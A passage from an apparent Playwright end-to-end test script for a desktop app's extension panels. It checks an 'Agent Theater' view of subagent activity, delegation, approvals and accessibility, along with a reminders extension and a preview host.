  reportAgent(child.id, child.parentId, child.name, nestedPrompt);
  await theater.getByRole('button', { name: 'Review regression coverage — Working', exact: true }).click();
  await expect(theater.locator('.comet[data-kind="delegation"][data-from="child-review"][data-to="nested-review"]')).toHaveCount(1);
  await expect(theater.locator('#parent')).toHaveText(first.name);
  await expect(theater.locator('#brief')).toHaveText(nestedPrompt);
  child.status = 'done';
  child.outcome = 'Two regression cases are missing: empty input and a BOM-led file.';
  await expect(theater.locator('#outcome')).toContainText('Two regression cases are missing');
  await expect(theater.locator('.activity-ripple[data-kind="report"][data-agent="nested-review"]')).toHaveCount(1);
  await expect(theater.locator('#network-event')).not.toContainText('→');
  await expect(theater.locator('.comet')).toHaveCount(0);
  first.detail = 'Checking a new case while another agent appears.';
  await expect(theater.locator('.activity-ripple[data-agent="child-review"]')).toHaveCount(1);
  chat.agents.push({ id: 'bad-parent', parentId: 'bad-parent', name: 'Missing parent metadata', status: 'running' });
  await expect(theater.locator('.network-node[data-agent="bad-parent"]')).toHaveCount(1);
  assert.equal(await theater.locator('.activity-ripple[data-agent="child-review"]').count(), 0, 'layout change removes the ripple before its normal expiry');
  await expect(theater.locator('#network-event')).toContainText('parent relationship unavailable');
  await expect(theater.locator('.comet[data-from="bad-parent"]')).toHaveCount(0);
  chat.agents = chat.agents.filter(agent => agent.id !== 'bad-parent');
  await expect(theater.locator('.network-node[data-agent="bad-parent"]')).toHaveCount(0);
  // The previous selection scrolled the inspector into view in a nested frame.
  // Bring the control back before clicking and check the transition itself.
  const pause = theater.getByRole('button', { name: 'Pause motion', exact: true });
  await pause.scrollIntoViewIfNeeded();
  await pause.click();
  await expect(theater.locator('#motion')).toHaveAttribute('aria-pressed', 'true');
  assert.equal(await workingNode.locator('..').locator('.node-pulse').evaluate(node => getComputedStyle(node).animationName), 'none');
  first.detail = 'Checking the paused animation still updates progress.';
  chat.operations.push({ sequence: 8, agentId: 'root', atUnixMillis: Date.now(), station: 'devbox', label: 'devbox deploy', state: 'requested' });
  await expect(headline).toContainText('Deploy to Devbox');
  await expect(headline).toContainText('Requested');
  await expect(headline).not.toContainText('ready');
  for (const [label, observation] of [['devbox status', 'Platform namespace · 2 of 3 workloads ready'], ['devbox check', 'HTTPS passed · sign-in untested']]) {
    chat.operations.push({ sequence: chat.operations.length + 1, agentId: 'root', atUnixMillis: Date.now(), station: 'devbox', label, state: 'completed', observation });
    await expect(headline).toContainText(observation);
  }
  await expect(theater.locator('.flight, .arrival')).toHaveCount(0);
  await expect(theater.locator('#network-event')).toContainText('Progress updated');
  await expect(theater.locator('.comet')).toHaveCount(0);
  await theater.getByRole('button', { name: 'Resume motion', exact: true }).click();
  await expect(theater.locator('.comet')).toHaveCount(0); // Resume does not replay missed signals.
  await theater.locator('.network-node[data-agent="child-review"]').click();
  await expect(theater.locator('#detail-name')).toHaveText('Check the parser');
  await theater.getByRole('button', { name: 'Review regression coverage — Finished', exact: true }).click();
  await page.getByRole('button', { name: 'Maximize Agent Theater', exact: true }).click();
  await theater.getByRole('button', { name: 'Open recorded transcript for Review regression coverage' }).click();
  const details = page.locator('.subagent-panel');
  await expect(details).toHaveAccessibleName('Sub-agent: Review regression coverage');
  await expect(details).toBeInViewport();
  await page.getByRole('button', { name: 'Restore layout', exact: true }).click();
  await expect(details.locator('details[open]')).toContainText(nestedPrompt);
  await details.getByText('Instructions', { exact: true }).click();
  await expect(details.locator('.subagent-prompt')).not.toHaveAttribute('open');
  await theater.getByRole('button', { name: 'Open recorded transcript for Review regression coverage' }).click();
  await expect(details.locator('details[open]')).toContainText(nestedPrompt);
  await expect(details).not.toContainText(first.brief);
  chat.activityTruncated = true;
  await expect(theater.locator('#partial')).toBeVisible();
  chat.activityTruncated = false;
  await expect(theater.locator('#partial')).not.toBeVisible();

  // Dozens of simultaneous assignments: counts, attention, search and stable detail.
  chat.agents = [{ id: 'root', status: 'running' }, ...theaterAgents()];
  await expect(theater.locator('[data-filter="all"] strong')).toHaveText('48');
  await expect(theater.locator('.network-node')).toHaveCount(49);
  const visibleCaptions = theater.locator('.node-caption[display="inline"]');
  assert.ok(await visibleCaptions.count() > 0 && await visibleCaptions.count() <= 12);
  const labelBoxes = await visibleCaptions.evaluateAll(nodes => nodes.map(node => { const r = node.getBoundingClientRect(); return { x: r.x, y: r.y, right: r.right, bottom: r.bottom }; }));
  for (let i = 0; i < labelBoxes.length; i++) for (let j = i + 1; j < labelBoxes.length; j++) {
    const a = labelBoxes[i], b = labelBoxes[j];
    assert.ok(a.right <= b.x || b.right <= a.x || a.bottom <= b.y || b.bottom <= a.y, 'activity labels do not overlap');
  }
  await expect(theater.locator('#network-limit')).not.toBeVisible();
  await expect(theater.locator('[data-filter="attention"] strong')).toHaveText('5');
  await expect(theater.locator('[data-filter="working"] strong')).toHaveText('12');
  await expect(theater.locator('[data-filter="finished"] strong')).toHaveText('30');
  await expect(theater.locator('[data-filter="other"] strong')).toHaveText('1');
  // The spend ticker sums the reported figures; the Timeline draws one lane
  // per agent, capped, live bars for every unfinished reported run.
  await expect(theater.locator('#spend')).toContainText('1.0M tokens across agents');
  await theater.getByRole('button', { name: 'Timeline', exact: true }).click();
  await expect(theater.locator('#lane-map .lane')).toHaveCount(40);
  await expect(theater.locator('#lane-note')).toContainText('first 40 of 48');
  await expect(theater.locator('#lane-map .lane-bar.running')).toHaveCount(15);
  await expect(theater.locator('#cast')).not.toBeVisible();
  await theater.locator('.lane[data-agent="review-12"]').click();
  await expect(theater.locator('#detail-name')).toHaveText('Choose parser compatibility policy');
  await theater.getByRole('button', { name: 'Tasks', exact: true }).click();
  await expect(theater.locator('#lanes')).not.toBeVisible();
  await theater.locator('[data-filter="attention"]').click();
  await expect(theater.locator('#cast > li:visible')).toHaveCount(5);
  await theater.getByRole('button', { name: 'Choose parser compatibility policy — Needs input', exact: true }).click();
  await expect(theater.locator('#progress')).toContainText('Should legacy parser input remain supported');
  const selected = theater.locator('.task[aria-current="true"]');
  await selected.focus();
  const frame = await inner(page);
  await frame.evaluate(() => {
    window.restoreConstellationPoll = lazybox.subagents.focused;
    lazybox.subagents.focused = async () => { throw new Error('Connection lost'); };
  });
  await expect(theater.locator('#status')).toHaveText('Activity disconnected');
  assert.equal(await theater.locator('.network-node[data-tone="active"] .node-halo').first().evaluate(node => getComputedStyle(node).animationName), 'none');
  await theater.locator('#network summary').click();
  await theater.locator('#network summary').click();
  assert.equal(await theater.locator('.network-node[data-tone="active"] .node-halo').first().evaluate(node => getComputedStyle(node).animationName), 'none');
  await theater.locator('#show-files').click();
  const previousWalks = await atlas.getAttribute('data-walks');
  chat.touches.push({ sequence: 49, path: 'missed.go', agentId: 'root', kind: 'read', atUnixMillis: Date.now() });
  chat.operations.find(op => op.sequence === 8).state = 'completed';
  await frame.evaluate(() => { lazybox.subagents.focused = window.restoreConstellationPoll; });
  await expect(theater.locator('#status')).toContainText('live activity');
  await expect(theater.locator('#atlas-list')).toContainText('missed.go');
  await expect(atlas).toHaveAttribute('data-walks', previousWalks);
  await expect(theater.locator('.comet, .activity-ripple, .flight, .arrival')).toHaveCount(0);
  await theater.locator('#show-agents').click();
  // A longer badge can wrap beneath the icon. Its height must not cancel the incoming flight.
  const scene = theater.locator('#operations');
  await scene.evaluate(node => { node.style.width = '820px'; });
  await expect(theater.locator('#network-map')).toBeVisible();
  const beforeWrap = await theater.locator('#world').evaluate(node => node.offsetHeight);
  chat.operations.push({ sequence: 11, agentId: 'root', atUnixMillis: Date.now(), station: 'devbox', label: 'devbox status',
    state: 'completed', observation: 'Platform namespace · no active workloads observed' });
  await expect(headline).toContainText('no active workloads observed');
  await expect.poll(() => theater.locator('#world').evaluate(node => node.offsetHeight)).toBeGreaterThan(beforeWrap);
  const arrival = flight('root', 'devbox');
  await expect(arrival).toHaveCount(1);
  assert.ok(await arrival.evaluate(node => new Promise(resolve => requestAnimationFrame(() =>
    requestAnimationFrame(() => resolve(node.isConnected))))), 'the same trip survives badge reflow');
  await scene.evaluate(node => { node.style.width = ''; });
  await selected.focus();
  const before = await frame.locator('.name').allTextContents();
  chat.agents.find(a => a.id === 'review-0').status = 'failed';
  await expect(theater.locator('[data-filter="attention"] strong')).toHaveText('6');
  await expect(theater.locator('#detail-name')).toHaveText('Choose parser compatibility policy');
  await expect(selected).toBeFocused();
  // Refresh updates content in place, without reordering the task list.
  assert.deepEqual(await frame.locator('.name').allTextContents(), before);
  await theater.getByLabel('Search agents').fill('retry');
  await expect(theater.locator('#cast > li:visible')).toHaveCount(1);
  await expect(theater.locator('#filtered-selection')).toBeVisible();
  await theater.getByRole('button', { name: 'Clear filters' }).click();
  await theater.getByRole('button', { name: 'Delegation', exact: true }).click();
  await theater.getByRole('button', { name: 'Collapse Review parser · case 1' }).click();
  await expect(theater.getByRole('button', { name: 'Review transport · case 2 — Working', exact: true })).not.toBeVisible();
  await theater.getByRole('button', { name: 'Expand Review parser · case 1' }).click();
  await theater.getByRole('button', { name: 'Review permissions · case 3 — Working', exact: true }).click();
  await expect(theater.locator('#parent')).toHaveText('Review transport · case 2');
  await theater.getByRole('button', { name: 'Tasks', exact: true }).click();
  await page.emulateMedia({ reducedMotion: 'reduce' });
  await expect(theater.getByRole('button', { name: 'Reduced motion', exact: true })).toBeDisabled();
  assert.equal(await theater.locator('[data-working="true"] .node-pulse').first().evaluate(node => getComputedStyle(node).animationName), 'none');
  await expect(theater.locator('.comet')).toHaveCount(0);
  assert.equal(await theater.locator('[data-tone="active"] .state').first().evaluate(node => getComputedStyle(node, '::before').animationName), 'none');
  await theater.getByLabel('Search agents').fill('case 48');
  await theater.locator('#cast').getByRole('button', { name: /case 48 — Not reported/ }).click();
  await expect(theater.locator('#detail-state')).toContainText('Duration unavailable');
  await theater.getByRole('button', { name: 'Open recorded transcript for Verify extensions · case 48' }).click();
  await expect(theater.locator('#notice')).toContainText('could not be opened');
  await expect(page.getByRole('status').filter({ hasText: 'No recorded transcript is available here' })).toBeVisible();
  chat.agents.find(a => a.id === 'review-47').name = '';
  chat.agents.find(a => a.id === 'review-47').brief = '';
  await theater.getByRole('button', { name: 'Clear filters' }).click();
  await expect(theater.getByRole('button', { name: 'Unnamed agent · eview-47 — Not reported', exact: true })).toBeVisible();
  await theater.getByRole('button', { name: 'Review permissions · case 3 — Working', exact: true }).click();
  await expect(theater.locator('#notice')).not.toBeVisible();
  await page.setViewportSize({ width: 1440, height: 1000 });
  await reviewShot(page, { path: '.cache/agent-theater-scale.png' });
  await frame.locator('html').evaluate(node => { node.style.width = '390px'; });
  assert.equal(await frame.evaluate(() => document.querySelector('main').scrollWidth <= 390), true, 'narrow panel has no horizontal overflow');
  await expect(theater.getByLabel('Agent state legend')).toContainText('Working');
  await expect.poll(() => frame.evaluate(() => {
    const svg = document.querySelector('#network-map').getBoundingClientRect();
    const caption = document.querySelector('.node-caption[display="inline"]');
    return caption ? Number.parseFloat(getComputedStyle(caption).fontSize) * Math.min(svg.width / 900, svg.height / 250) : 0;
  })).toBeGreaterThanOrEqual(10.9);
  await theater.getByRole('button', { name: 'Center selected', exact: true }).click();
  await expect.poll(() => frame.evaluate(() => {
    const node = document.querySelector('.network-node.selected').getBoundingClientRect();
    const viewport = document.querySelector('.network-viewport').getBoundingClientRect();
    return node.x >= viewport.x && node.right <= viewport.right;
  })).toBe(true);
  await frame.locator('html').evaluate(node => { node.style.width = ''; });
  // The visual cap never removes access to an agent in the task list.
  const originalAgents = chat.agents;
  chat.agents = [...originalAgents, ...Array.from({ length: 13 }, (_, index) => ({ id: `overflow-${index}`, parentId: 'root', name: `Additional completed check ${index}`, status: 'done' }))];
  await expect(theater.locator('[data-filter="all"] strong')).toHaveText('61');
  await expect(theater.locator('.network-node')).toHaveCount(61); // Main + 60 shown.
  await expect(theater.locator('#network-limit')).toContainText('Showing 60 of 61');
  await theater.locator('#cast').getByRole('button', { name: 'Additional completed check 12 — Finished', exact: true }).click();
  await expect(theater.locator('.network-node[data-agent="overflow-12"]')).toHaveAttribute('aria-pressed', 'true');
  chat.agents = originalAgents;
  await expect(theater.locator('[data-filter="all"] strong')).toHaveText('48');
  // A navigation failure belongs to the originating conversation, even if focus changes in flight.
  await frame.evaluate(() => {
    const show = lazybox.conversations.show, focused = lazybox.subagents.focused;
    window.restoreTheaterNavigation = () => { lazybox.conversations.show = show; lazybox.subagents.focused = focused; };
    lazybox.conversations.show = () => new Promise((_, reject) => { window.rejectTheaterNavigation = reject; });
    lazybox.subagents.focused = async () => window.theaterOtherSession ? { sessionId: 'other-session', mainStatus: 'ready', agents: [] } : focused();
  });
  await theater.getByRole('button', { name: 'Open conversation', exact: true }).click();
  await frame.evaluate(() => { window.theaterOtherSession = true; });
  await expect(theater.locator('#empty')).toContainText('No subagents yet');
  await expect(ops).not.toContainText('go test');
  await expect(theater.locator('.network-node')).toHaveCount(1);
  await expect(theater.locator('.comet')).toHaveCount(0);
  await expect(theater.locator('#network-event')).toContainText('Earlier work is not replayed');
  await frame.evaluate(() => { window.rejectTheaterNavigation(new Error('Previous conversation unavailable')); });
  await expect(theater.locator('#notice')).not.toBeVisible();
  await frame.evaluate(() => { window.restoreTheaterNavigation(); });
  // An approval from before the map existed: the panel runs without file
  // paths, the section is one sentence and one button, and the button asks
  // Lazybox for its own approval sheet (lazybox.access.review).
  const approved = f.extensions.approvals.get('agent-theater');
  f.extensions.approvals.set('agent-theater', { ...approved, grants: approved.grants.filter(grant => !['read:subagent-files', 'read:operations'].includes(grant)) });
  const allow = theater.getByRole('button', { name: 'Allow file paths…', exact: true });
  await expect(theater.locator('#ops-review')).toBeVisible({ timeout: 15_000 });
  await theater.locator('#show-files').click();
  await expect(allow).toBeVisible();
  await expect(theater.locator('.ops-stations')).not.toBeVisible();
  await expect(theater.locator('#ops-review')).toBeVisible();
  await expect(theater.locator('#ops-body')).not.toBeVisible();
  await expect(theater.locator('#atlas-map')).not.toBeVisible();
  await theater.locator('#atlas-locked').scrollIntoViewIfNeeded();
  await reviewShot(page, { path: '.cache/agent-theater-locked.png' });
  await allow.click();
  const approval = page.locator('.extension-approval');
  await expect(approval).toBeVisible();
  await expect(approval.getByRole('list', { name: 'What it can do' })).toContainText('See which files agents touch');
  await approval.getByRole('button', { name: 'Close without allowing' }).click();
  await expect(approval).toHaveCount(0);
  // Closed once: the panel cannot raise it again. Lazybox leaves a notice in
  // its place, the panel says where the sheet is, and the person's own button
  // still opens it.
  await allow.click();
  await expect(theater.locator('#atlas-elsewhere')).toBeVisible();
  const notices = page.getByRole('list', { name: 'Extension notices' });
  await expect(notices).toContainText('asks for more access');
  await expect(approval).toHaveCount(0);
  await notices.getByRole('button', { name: 'Review access', exact: true }).click();
  await expect(approval).toBeVisible();
  await approval.getByRole('button', { name: 'Close without allowing' }).click();
  await expect(approval).toHaveCount(0);
  await f.extensions.handle('SetExtensionEnabled', { id: 'agent-theater', enabled: false });
  await expect(theater.locator('#stage')).not.toBeVisible();
  await page.locator('summary[aria-label="Panels"]').click();
  await expect(page.locator('.panels-menu').getByRole('button', { name: 'Open Agent Theater', exact: true })).toHaveCount(0);
  await page.keyboard.press('Escape');
  await page.keyboard.press('Meta+k');
  await palette.getByRole('combobox', { name: 'Search commands' }).fill('Agent Theater');
  await expect(palette.getByRole('option', { name: /Open Agent Theater/ })).toHaveCount(0);
  await page.keyboard.press('Escape');
  await drainPageErrors(errors);
  assert.deepEqual(errors, [], 'no page errors in Agent Theater');
  await page.close();
}

async function panels(browser) {
  // Exercise the embedded preview host with the real SDK and starter.
  const preview = await browser.newPage();
  const previewErrors = []; await collectPageErrors(preview, previewErrors);
  const power = 'services/runner/code/internal/power/';
  const previewURL = new URL('/preview', shown).href;
  const host = (await readFile(power + 'preview.html', 'utf8')).replaceAll('{{.Name}}', 'Demo')
    .replaceAll('{{.Attention}}', 'true').replaceAll('{{.URL}}', JSON.stringify(previewURL + '/index.html'));
  await preview.route('**/preview**', route => {
    const name = new URL(route.request().url()).pathname.slice('/preview/'.length);
    return route.fulfill(name ? { path: power + 'extensions/' + (name.startsWith('_lazybox/') ? name.replace('_lazybox/', 'runtime/') : 'starter/' + name) }
      : { contentType: 'text/html', body: host });
  });
  await preview.goto(previewURL);
  const sample = preview.frameLocator('iframe').locator('#status');
  const decisions = preview.frameLocator('iframe').locator('#items li');
  await expect(sample).toHaveText('1 needs you');
  await expect(decisions).toContainText(['Which build?']);
  await preview.selectOption('select', 'Mixed');
  await expect(sample).toHaveText('2 need you');
  await expect(decisions).toHaveCount(2);
  await expect(decisions.last()).toContainText('Run the documentation build?');
  await expect(decisions.getByRole('button')).toHaveCount(0);
  await preview.selectOption('select', 'Denied');
  await expect(sample).toContainText('Unavailable in preview');
  await expect(decisions).toHaveCount(0);
  await preview.selectOption('select', 'Empty');
  await expect(sample).toHaveText('Nothing needs you');
  await preview.selectOption('select', 'Denied');
  await expect(sample).toContainText('Unavailable in preview');
  await drainPageErrors(previewErrors);
  assert.deepEqual(previewErrors, []);
  await preview.close();
  await scenario(browser, 'dark', true);
  await scenario(browser, 'light', false);
  await extensionPanelDiscovery(browser);
  const page = await browser.newPage();
  const errors = []; await collectPageErrors(page, errors);
  await page.goto(url);
  await page.locator('summary[aria-label="Panels"]').click();
  await page.getByRole('button', { name: 'New Extensions panel', exact: true }).click();
  await f.extensions.installLegacy('reminders');
  await f.extensions.handle('ApproveExtension', {id:'reminders', grants:['manage:reminders']});
  await page.reload();
  await page.getByRole('button', {name:'Open Reminders', exact:true}).click();
  const reminders = page.frameLocator('iframe.extension-frame').frameLocator('iframe');
  await expect(reminders.getByText('No reminders scheduled.')).toBeVisible();
  const tomorrowMorning = await page.evaluate(() => {
    const date = new Date();
    date.setDate(date.getDate() + 1);
    date.setHours(9, 0, 0, 0);
    return date.toISOString();
  });
  await reminders.getByLabel('Remind me').selectOption('tomorrow');
  await reminders.getByLabel('What should you check?').fill('Morning follow-up');
  await reminders.getByLabel('What should you check?').press('Enter');
  const morning = reminders.getByRole('listitem').filter({ hasText: 'Morning follow-up' });
  await expect(morning.locator('time')).toHaveAttribute('datetime', tomorrowMorning);
  await morning.getByRole('button', { name: 'Cancel' }).click();
  await reminders.getByLabel('Remind me').selectOption('15');
  await reminders.getByLabel('What should you check?').fill('Check the build');
  await reminders.getByRole('button', { name: 'Set reminder' }).click();
  await expect(reminders.locator('#scheduled')).toContainText('Check the build');
  const frame = await inner(page);
  assert.match(await frame.evaluate(() => lazybox.reminders.create('Past', 1).catch(e => e.message)), /future time/);
  await reminders.getByLabel('What should you check?').fill('Cancel this');
  await reminders.getByRole('button', { name: 'Set reminder' }).click();
  const cancelled = reminders.getByRole('listitem').filter({ hasText: 'Cancel this' });
  await cancelled.getByRole('button', { name: 'Cancel' }).click();
  await expect(cancelled).toHaveCount(0);

  const revoked = await frame.evaluate(() => lazybox.reminders.create('Disabled follow-up', Date.now() + 3600000));

  // Set a short deadline through the same SDK used by the panel and leave it.
  await frame.evaluate(() => lazybox.reminders.create('Review results', Date.now() + 1500));
  await page.getByRole('combobox', { name: 'Extension panel' }).selectOption({ label: 'Agent board' });
  const live = page.locator('.account-notice').filter({ hasText: 'Review results' });
  await expect(live).toBeVisible();
  await expect(live.locator('small')).toContainText('Reminders ·');
  await live.getByRole('button', { name: 'Snooze 15 min' }).click();
  await expect(live).toBeHidden();
  await page.goto('about:blank');
  await page.clock.install({ time: new Date(Date.now() + 16 * 60000) });
  await page.goto(url);
  const due = page.locator('.account-notice').filter({ hasText: 'Check the build' });
  await expect(due).toBeVisible();
  await expect(live).toBeVisible();
  await live.getByRole('button', { name: 'Done' }).click();
  await due.getByRole('button', { name: 'Done' }).click();
  await f.extensions.handle('SetExtensionEnabled', { id: 'reminders', enabled: false });
  await page.reload();
  await expect.poll(() => page.evaluate(id => Object.keys(localStorage).some(key => key.endsWith(':' + id)), revoked)).toBe(false);
  await expect(page.locator('.page-layout')).toBeVisible();
  await expect(due).toHaveCount(0);
  await drainPageErrors(errors);assert.deepEqual(errors, [], 'no page errors in the reminders panel');
  async function installPanel(name) {
    await page.getByRole('combobox', { name: 'Extension panel' }).selectOption({ label: 'All extensions…' });
    const row = page.locator('.extension-home li').filter({ has: page.getByText(name, { exact: true }) });
    await row.getByRole('button', { name: 'Install' }).click();
    await page.getByRole('dialog', { name: 'Allow ' + name + '?' }).getByRole('button', { name: 'Allow and turn on' }).click();
    await page.getByRole('region', { name: name + ' details' }).getByRole('button', { name: 'Open ' + name, exact: true }).click();
    return page.frameLocator('iframe.extension-frame').frameLocator('iframe');
  }
  await checkMissionPlanning(await installPanel('Mission Planning'), f);
  await drainPageErrors(errors);
  assert.deepEqual(errors, [], 'workflow panels produced no page errors');
  await page.close();
}

let browser;
try {
  browser = await webkit.launch();
  if (suite === 'all' || suite === 'disk') await diskCleanup(browser);
  if (suite === 'all' || suite === 'panels') await panels(browser);
  if (suite === 'all' || suite === 'theater') await agentTheater(browser);
  console.log('extensions: ok', suite);
} finally {
  await browser?.close();
  await server.close();
  await f.close();
  leak.close(); approved.close();
}
